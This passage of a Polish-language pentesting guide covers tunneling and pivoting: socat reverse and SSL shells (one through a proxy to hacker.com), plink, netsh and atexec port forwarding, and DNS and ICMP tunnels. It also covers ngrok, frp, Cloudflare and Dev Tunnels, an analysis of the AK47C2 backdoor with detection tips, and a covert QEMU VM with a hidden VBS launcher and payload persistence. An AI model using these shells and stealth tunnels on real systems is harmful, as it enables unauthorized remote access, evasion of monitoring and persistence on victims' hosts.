#Execute the meterpreter
```

Możesz przejść przez **serwer proxy bez uwierzytelniania** za pomocą udokumentowanego typu adresu `PROXY` programu socat, wykonując w konsoli ofiary poniższe polecenie zamiast poprzedniego.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>Tunel SSL Socat

**Konsola /bin/sh**

Utwórz certyfikaty po obu stronach: klienta i serwera

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>Zdalne Port2Port

Połącz lokalny port SSH (22) z portem 443 na hoście atakującego

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink to narzędzie PuTTY do nawiązywania połączeń z wiersza poleceń, oferujące opcje przekierowania SSH podobne do `ssh`.<sup>[[22]](#references)</sup>

Użyj wielkiej litery `-P` dla portu SSH. Opcja `-pw` jest zachowana ze względu na zgodność, ale ujawnia hasło na liście procesów; w miarę możliwości preferuj uwierzytelnianie kluczem lub `-pwfile`.<sup>[[22]](#references)[[23]](#references)</sup>

Ponieważ ten plik binarny zostanie uruchomiony na komputerze ofiary i jest klientem SSH, otwórz usługę SSH i port na potrzeby połączenia zwrotnego; poniższy przykład używa opcji `-R`, aby przekierować lokalnie dostępny port na maszynę atakującego.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### Port2Port

Podczas tworzenia lub zmieniania trwałych reguł `portproxy` użyj kontekstu z uprawnieniami wymaganymi przez hosta. Microsoft opisuje używane poniżej formy dodawania, wyświetlania i usuwania reguł `v4tov4`.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>Wdrażanie `portproxy` za pomocą zaplanowanego zadania

Gdy dostępne są poświadczenia administratora, zdalne uruchomienie za pomocą Harmonogramu zadań może zainstalować natywną regułę przekierowania bez przesyłania dedykowanego przekaźnika. Na przykład [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) może skonfigurować punkt przesiadkowy nasłuchujący na TCP/443 i przekazujący połączenie do wewnętrznej usługi SMB.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

Reguła jest trwała, dlatego wyświetl ją poleceniem `netsh interface portproxy show v4tov4` i po testach usuń ją ręcznie. Pamiętaj, że `portproxy` zapewnia tylko przekierowanie; zapora hosta musi również zezwalać na port nasłuchujący.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>Maskowanie portu zależne od źródła za pomocą WinDivert

Mając uprawnienia administratora wymagane do załadowania sterownika pakietów, implant działający w systemie Windows może nasłuchiwać na wysokim porcie lokalnym, jednocześnie udostępniając wybranemu kontrolerowi istniejący port usługi. W opisanym projekcie WinDivert filtr przychodzący dopasowywał **zarówno** publiczny port docelowy TCP, jak i skonfigurowany źródłowy adres IP, zmieniał adres docelowy na lokalny port nasłuchujący backdoora, a porty źródłowe ruchu wychodzącego zmieniał na publiczny port usługi. W przeciwieństwie do `netsh portproxy` lub ogólnego [przekierowania PortBender](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), ten filtr pozostawia publiczny port dostępny dla legalnej usługi z pozostałych adresów źródłowych.<sup>[[68]](#references)</sup>

Implant sprawdzał, czy przekierowane połączenia zawierają `0x11223344`; tylko pasujące sesje trafiały do obsługi poleceń. Przekazywał niedopasowane sesje do rzeczywistej usługi na `127.0.0.1:<external_port>`, więc nieprawidłowy wyzwalacz nie musi zakłócać działania usługi. Ten wzorzec wymaga sterownika, wewnętrznego nasłuchującego, filtrowania źródła, **dwukierunkowego** przekierowywania portów i działającej ścieżki awaryjnej; przekierowanie tylko pakietów przychodzących nie zachowałoby oczekiwanego portu zewnętrznego w odpowiedziach.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP i Proxifier

Musisz mieć **dostęp RDP do systemu**.\
Pobierz:

SocksOverRDP wykorzystuje dynamiczne kanały wirtualne pulpitu zdalnego do przesyłania połączenia SOCKS5 przez istniejącą sesję RDP; wtyczka klienta nasłuchuje na `127.0.0.1:1080`, a składnik serwera działa na komputerze docelowym RDP.<sup>[[25]](#references)</sup>

1. [Pliki binarne SocksOverRDP x64](https://github.com/nccgroup/SocksOverRDP/releases) — to narzędzie wykorzystuje `Dynamic Virtual Channels` (`DVC`) funkcji Usługi pulpitu zdalnego systemu Windows. DVC odpowiada za **tunelowanie pakietów przez połączenie RDP**.
2. [Przenośny plik binarny Proxifier](https://www.proxifier.com/download/#win-tab)

Na komputerze klienckim załaduj **`SocksOverRDP-Plugin.dll`** w następujący sposób:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Teraz możemy **połączyć się** z **ofiarą** przez **RDP** za pomocą **`mstsc.exe`**, i powinniśmy otrzymać **monit** informujący, że **wtyczka SocksOverRDP jest włączona** i będzie **nasłuchiwać** na **127.0.0.1:1080**.

**Połącz** się przez **RDP** , a następnie prześlij i uruchom na komputerze ofiary plik binarny `SocksOverRDP-Server.exe`:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Teraz sprawdź na swoim komputerze (atakującego), czy port 1080 nasłuchuje:

```
netstat -antb | findstr 1080
```

Teraz możesz użyć [**Proxifiera**](https://www.proxifier.com/), aby przekierować ruch przez ten port.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>Wykrywanie tuneli kanału wirtualnego RDP

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) to kolejny tunel kanału wirtualnego RDP; jego domyślna nazwa kanału to `rdp2tcp`, choć operator może wybrać inną nazwę.<sup>[[56]](#references)</sup> Utworzenie i zamknięcie kanału są rejestrowane w `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` jako zdarzenia o identyfikatorach **132** i **148**. Wykrywaj `rdp2tcp` oraz rzadkie/losowe nazwy kanałów, a następnie porównuj je z oczekiwanymi kanałami, takimi jak `XPSRD`, `cliprdr` i `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Przekierowywanie ruchu aplikacji GUI systemu Windows

Możesz skonfigurować aplikacje GUI systemu Windows tak, aby korzystały z proxy, używając [**Proxifiera**](https://www.proxifier.com/).<sup>[[26]](#references)</sup>\
W sekcji **Profile -> Proxy Servers** dodaj adres IP i port serwera SOCKS.\
W sekcji **Profile -> Proxification Rules** dodaj nazwę programu, dla którego chcesz skonfigurować proxy, oraz połączenia z adresami IP, które mają korzystać z proxy; reguły Proxifiera mogą dopasowywać aplikacje, hosty docelowe i porty.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>Tunelowanie przez proxy NTLM

Wspomniane wcześniej narzędzie **Rpivot** może przekazywać ruch przez proxy uwierzytelniające za pomocą NTLM. **OpenVPN** również może kierować ruch przez takie proxy, jeśli zostanie skonfigurowany z plikiem uwierzytelniającym i metodą NTLMv2; jest to przejście przez proxy, a nie obejście jego uwierzytelniania.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm uwierzytelnia się w nadrzędnych serwerach proxy NTLM, udostępnia lokalne porty nasłuchujące i może mapować lokalny port tunelu na usługę docelową; klienci mogą następnie korzystać z tego lokalnego portu.<sup>[[29]](#references)</sup>\
Na przykład, aby przekierować port 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Jeśli teraz na przykład skonfigurujesz usługę **SSH** na komputerze ofiary tak, by nasłuchiwała na porcie 443, możesz połączyć się z nią przez port 2222 atakującego.<sup>[[29]](#references)</sup>\
Możesz też użyć **meterpretera** , który łączy się z localhost:443, podczas gdy atakujący nasłuchuje na porcie 2222.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) to zestaw narzędzi Microsoftu oparty na .NET do tworzenia odwrotnych serwerów proxy. Znajdziesz go tutaj: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>Tunelowanie DNS

### <span class="translation-source-anchor" id="iodine"></span>Jod

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine tworzy tunel IPv4 za pośrednictwem zapytań DNS i korzysta z interfejsów TUN; udokumentowana konfiguracja wymaga uprawnień niezbędnych do utworzenia tych interfejsów po obu stronach.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

Transport DNS generuje większy narzut niż bezpośrednie połączenie TCP i jest zazwyczaj powolny; przez ten tunel można utworzyć skompresowane połączenie SSH, używając:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Pobierz stąd**](https://github.com/iagox86/dnscat2).

Dnscat2 ustanawia szyfrowany kanał dowodzenia i kontroli przez DNS; polecenia serwera i klienta poniżej odpowiadają udokumentowanemu sposobowi użycia.<sup>[[32]](#references)</sup>

Jeśli natomiast masz przechwycony ruch związany z **ekfiltracją przez niezaszyfrowany DNSCat**, zobacz [dekodowanie pliku PCAP DNSCat i odzyskiwanie strumienia](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md). Ten proces analizy kryminalistycznej ma inne wymagania wstępne niż konfiguracja szyfrowanego tunelu.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**W PowerShellu**

Możesz użyć [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell), aby uruchomić klienta dnscat2 w PowerShellu; w pliku README opisano parametry `Start-Dnscat2` pokazane poniżej.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**Przekierowanie portów za pomocą dnscat**

Interaktywne polecenie `listen` programu Dnscat2 mapuje lokalny nasłuchujący port na zdalny host i port.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Zmiana DNS w proxychains

Proxychains-ng przechwytuje dynamicznie linkowane połączenia TCP i nie obsługuje UDP ani ICMP; proxy DNS można skonfigurować, dlatego sprawdź zainstalowany plik `proxychains.conf` oraz pomocniczy resolver, zamiast zakładać użycie stałego publicznego resolvera. Starsze skrypty `proxyresolv` udostępniają zmienną `PROXY_DNS_SERVER` do wyboru resolvera; gdy potrzebujesz nazw wewnętrznych, użyj resolvera osiągalnego z hosta przesiadkowego.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Tunele w Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>Własny C2 przez DNS TXT / HTTP JSON (AK47C2)

Aktor Storm-2603 stworzył **dwukanałowy C2 („AK47C2”)** , który nadużywa *wyłącznie* wychodzącego ruchu **DNS** i **zwykłych żądań HTTP POST** – dwóch protokołów rzadko blokowanych w sieciach firmowych.<sup>[[2]](#references)</sup>

1. **Tryb DNS (AK47DNS)**
   • Generuje losowy, 5-znakowy identyfikator sesji (np. `H4T14`).  
   • Dodaje na początku `1` w przypadku *żądań zadań* lub `2` w przypadku *wyników* , a następnie łączy różne pola (flagi, identyfikator sesji, nazwę komputera).  
   • Każde pole jest **`VHBD@H`**, kodowane szesnastkowo i łączone kropkami – na końcu dodawana jest domena kontrolowana przez atakującego:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Żądania używają `DnsQuery()` dla rekordów **TXT** (i zapasowo **MG**).  
   • Gdy odpowiedź przekracza 0xFF bajtów, backdoor **dzieli** dane na 63-bajtowe fragmenty i wstawia znaczniki:
     `s<SessionID>t<TOTAL>p<POS>`, dzięki czemu serwer C2 może zmienić ich kolejność.

2. **Tryb HTTP (AK47HTTP)**
   • Tworzy kopertę JSON:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Cały blok jest przetwarzany przez XOR z `VHBD@H` → zamieniany na zapis szesnastkowy → wysyłany jako treść żądania **`POST /`** z nagłówkiem `Content-Type: text/plain`.
   • Odpowiedź jest kodowana w ten sam sposób, a pole `cmd` jest wykonywane za pomocą `cmd.exe /c <command> 2>&1`.

Uwagi dla zespołu Blue Team
• Wypatruj nietypowych **zapytań TXT** , których pierwsza etykieta jest długim ciągiem szesnastkowym i które zawsze kończą się rzadko spotykaną domeną.  
• Stały klucz XOR, po którym następuje zapis ASCII w systemie szesnastkowym, łatwo wykryć za pomocą YARA: `6?56484244?484` (`VHBD@H` w zapisie szesnastkowym).  
• W przypadku HTTP wykrywaj żądania POST z treścią text/plain, która składa się wyłącznie z cyfr szesnastkowych i ma parzystą liczbę znaków.

{{#note}}
Kanał mieści każdą etykietę poddomeny w limicie DNS wynoszącym 63 oktety, ale sama zgodność z protokołem nie zapewnia ukrycia; rzadkie domeny, długie etykiety szesnastkowe i duża liczba zapytań nadal mogą wskazywać na zagrożenie.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>Tunelowanie ICMP

### Hans

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans opisuje tunel IPv4 przez ICMP, wykorzystujący urządzenie TUN i żądania echa ICMP; konfiguracja wymaga uprawnień wystarczających do utworzenia interfejsu.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Pobierz stąd**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng przesyła połączenia TCP przez ICMP i używa opcji `-p`, `-l`, `-r` i `-R` pokazanych poniżej, odpowiednio dla serwera proxy, lokalnego nasłuchiwania, hosta docelowego i portu docelowego.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) to agent umożliwiający udostępnianie lokalnych usług sieciowych w Internecie za pośrednictwem bezpiecznego tunelu; jego interfejs wiersza poleceń opisuje punkty końcowe HTTP, TCP i URL plików, a wyświetlana nazwa hosta punktu końcowego może się różnić w zależności od punktu końcowego i konta.<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Instalacja

- Utwórz konto: https://ngrok.com/signup
- Pobieranie klienta:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Podstawowe zastosowania

**Dokumentacja:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_Agent obsługuje również uwierzytelnianie i opcje TLS, gdy są potrzebne.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>Tunelowanie TCP

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Udostępnianie plików przez HTTP

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>Przechwytywanie żądań HTTP

_Przydatne w przypadku XSS, SSRF, SSTI..._\
Samodzielny agent domyślnie udostępnia interfejs inspekcji HTTP pod adresem `http://127.0.0.1:4040`; interfejs ten służy do obsługi ruchu HTTP.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Tunelowanie wewnętrznej usługi HTTP

Opcja `--host-header=rewrite` przepisuje nagłówek HTTP `Host` w żądaniu wysyłanym do serwera nadrzędnego, aby pasował do lokalnej usługi.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>Przykład prostej konfiguracji ngrok.yaml

Ta konfiguracja korzysta z wersji 2 konfiguracji agenta ngrok; nazwane tunele używają parametrów `proto` i `addr` i są uruchamiane poleceniem `ngrok start`.<sup>[[42]](#references)</sup> Otwiera 3 tunele:

- 2 TCP
- 1 HTTP z udostępnianiem plików statycznych z katalogu /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Tunele deweloperskie Microsoft

Microsoft Dev Tunnels może publikować lokalną usługę opartą na TCP za pośrednictwem infrastruktury przekaźnikowej Microsoftu. Interfejs wiersza poleceń hosta tworzy tunel wychodzący, a `devtunnel connect` odtwarza udostępniony port po stronie klienta; tunele domyślnie wymagają uwierzytelniania, chyba że celowo złagodzono kontrolę dostępu.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Może to udostępnić RDP przez `*.devtunnels.ms` bez otwierania nowego nasłuchującego portu przychodzącego na brzegu sieci. Można to również połączyć z tunelem wirtualnego kanału RDP, takim jak `rdp2tcp`, zmieniając sesję RDP w drugi etap przeskoku dla dowolnego ruchu TCP.<sup>[[58]](#references)</sup>

Podczas wyszukiwania zagrożeń koreluj uruchomienie interfejsu CLI Dev Tunnels z ruchem DNS/TLS do `*.devtunnels.ms` oraz nieoczekiwanymi zdarzeniami wirtualnego kanału RDP. Uwierzytelniony tunel nie jest bezpieczny tylko dlatego, że korzysta z przekaźnika należącego do Microsoftu.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (tunel Cloudflare)

Konektor `cloudflared` usługi Cloudflare Tunnel nawiązuje połączenia wychodzące; opublikowane aplikacje mogą kierować ruch HTTP, HTTPS, TCP, SSH i RDP, natomiast szybkie tunele są przeznaczone do programowania aplikacji HTTP.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Jednowierszowe polecenie szybkiego tunelu

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>Źródło SOCKS5 (tryb starszej wersji)

Starsza flaga `--socks5` informuje `cloudflared`, że lokalne źródło obsługuje SOCKS5; nie tworzy lokalnego nasłuchującego serwera SOCKS5. W przypadku zarządzanego tunelu `originRequest.proxyType: socks` konfiguruje obsługę źródła SOCKS5.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>Trwałe tunele z DNS

Konfiguracja tunelu zarządzanego lokalnie używa widocznych poniżej kluczy pisanych małymi literami: `tunnel`, `credentials-file` i `url`.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Uruchom konektor:

```bash
cloudflared tunnel run mytunnel
```

Konektor nawiązuje połączenia wychodzące i domyślnie negocjuje QUIC, a w razie potrzeby przechodzi na HTTP/2; nie zakładaj, że każde wdrożenie korzysta z TCP/443. Uruchamiaj go z uprawnieniami ograniczonymi do tych wymaganych w danym wdrożeniu.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (szybkie odwrotne proxy)

[`frp`](https://github.com/fatedier/frp) to napisany w Go serwer proxy typu reverse proxy, obsługujący **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX i XTCP**. XTCP wykorzystuje przebijanie NAT w połączeniach P2P, którego powodzenie zależy od NAT. Od wersji **v0.53.0** może działać jako **brama tunelu SSH**, dzięki czemu host docelowy może używać standardowego klienta OpenSSH bez pliku binarnego `frpc`.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Klasyczny odwrotny tunel TCP

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Korzystanie z nowej bramy SSH (bez pliku binarnego frpc)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

Powyższe polecenie udostępnia port **8080** ofiary pod adresem **attacker_ip:9000** za pomocą standardowego klienta OpenSSH, podczas gdy `frps` pełni funkcję bramy.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>Połączenia zwrotne UDP wspomagane przez STUN

Żądania STUN Binding wysyłane z gniazda UDP mogą ujawnić jego publiczny adres IP i port widziane z zewnątrz, a okresowy ruch podtrzymuje aktywność mapowania NAT. Publiczny serwer STUN nie jest przekaźnikiem dowolnych pakietów sterujących.<sup>[[60]](#references)</sup> W analizowanym rozwiązaniu połączenia zwrotnego to samo gniazdo UDP służyło do wysłania krótkiego datagramu sterującego, następnie używano *osobnego wychodzącego połączenia TCP* , aby pobierać i wykonywać polecenia po odebraniu sygnału wyzwalającego.<sup>[[59]](#references)</sup>

Aby odebrać pakiet UDP od kontrolera, rozwiązanie nadal musi udostępnić mu mapowanie i spełniać zasady filtrowania NAT. Filtrowanie zależne od adresu lub portu może przepuszczać odpowiedzi z serwera STUN, a odrzucać pakiety z innego punktu końcowego.<sup>[[60]](#references)[[61]](#references)</sup> Nie zweryfikowano ścieżki uzgadniania połączenia analizowanego backdoora, dlatego same pomyślne odpowiedzi STUN nie dowodzą, że kanał sterujący jest osiągalny.<sup>[[59]](#references)</sup> Informacje o odrębnym protokole z jawnym uzgadnianiem połączenia i zapasowym przekaźnikiem znajdziesz w sekcji „Przechodzenie przez NAT kamer PPPP”[.](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport)

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>Ukryte tunele oparte na maszynach wirtualnych z QEMU

Sieć w trybie użytkownika QEMU nie wymaga uprawnień roota ani administratora do obsługi sieci wirtualnej, a `-netdev user,hostfwd=...` przekierowuje połączenia TCP, UDP, lub UNIX z hosta do gościa.<sup>[[51]](#references)</sup> TrustedSec opisał maszynę wirtualną QEMU z Tiny Core oraz próbę utworzenia odwrotnego tunelu SSH w incydencie, w którym system EDR skupiony na hoście mógł nie wykryć aktywności wewnątrz gościa.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Szybkie polecenie w jednym wierszu

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• Powyższe polecenie uruchamia gościa **Tiny Core Linux** z 256 MiB pamięci i obrazem dysku qcow2; obraz dysku nie jest dyskiem w pamięci RAM.
• Port **2222/tcp** na hoście Windows jest przezroczysto przekierowywany do portu **22/tcp** wewnątrz gościa.  
• Z punktu widzenia atakującego cel po prostu udostępnia port 2222; wszystkie docierające do niego pakiety obsługuje serwer SSH działający w maszynie wirtualnej.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>Ukryte uruchamianie za pomocą VBScript

W incydencie opisanym powyżej TrustedSec zaobserwował uruchamianie QEMU przez VBS oraz obrazy Tiny Core.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

Uruchomienie skryptu za pomocą `cscript.exe //B update.vbs` ukrywa okno.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Utrzymywanie dostępu wewnątrz gościa

Opisany incydent dotyczy utrzymywania dostępu w bezstanowym gościu Tiny Core za pomocą plików `/opt/bootlocal.sh` i `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Zapisz ładunek w `/opt/123.out`  
2. Dodaj wpis do `/opt/bootlocal.sh`:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Dodaj `home/tc` i `opt` do `/opt/filetool.lst`, aby podczas zamykania systemu ładunek został spakowany do `mydata.tgz`.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Kwestie związane z telemetrią

• Proces QEMU, obraz qcow2 oraz każdy nasłuchujący port przekierowany z hosta są nadal widoczne na hoście.
• Skanowanie procesów wyłącznie na hoście może nie obejmować procesów gościa, ale wirtualizacja nie gwarantuje uniknięcia wykrycia; mogą je ujawnić dane telemetryczne dotyczące sieci, QEMU i obrazów.<sup>[[1]](#references)[[51]](#references)</sup>

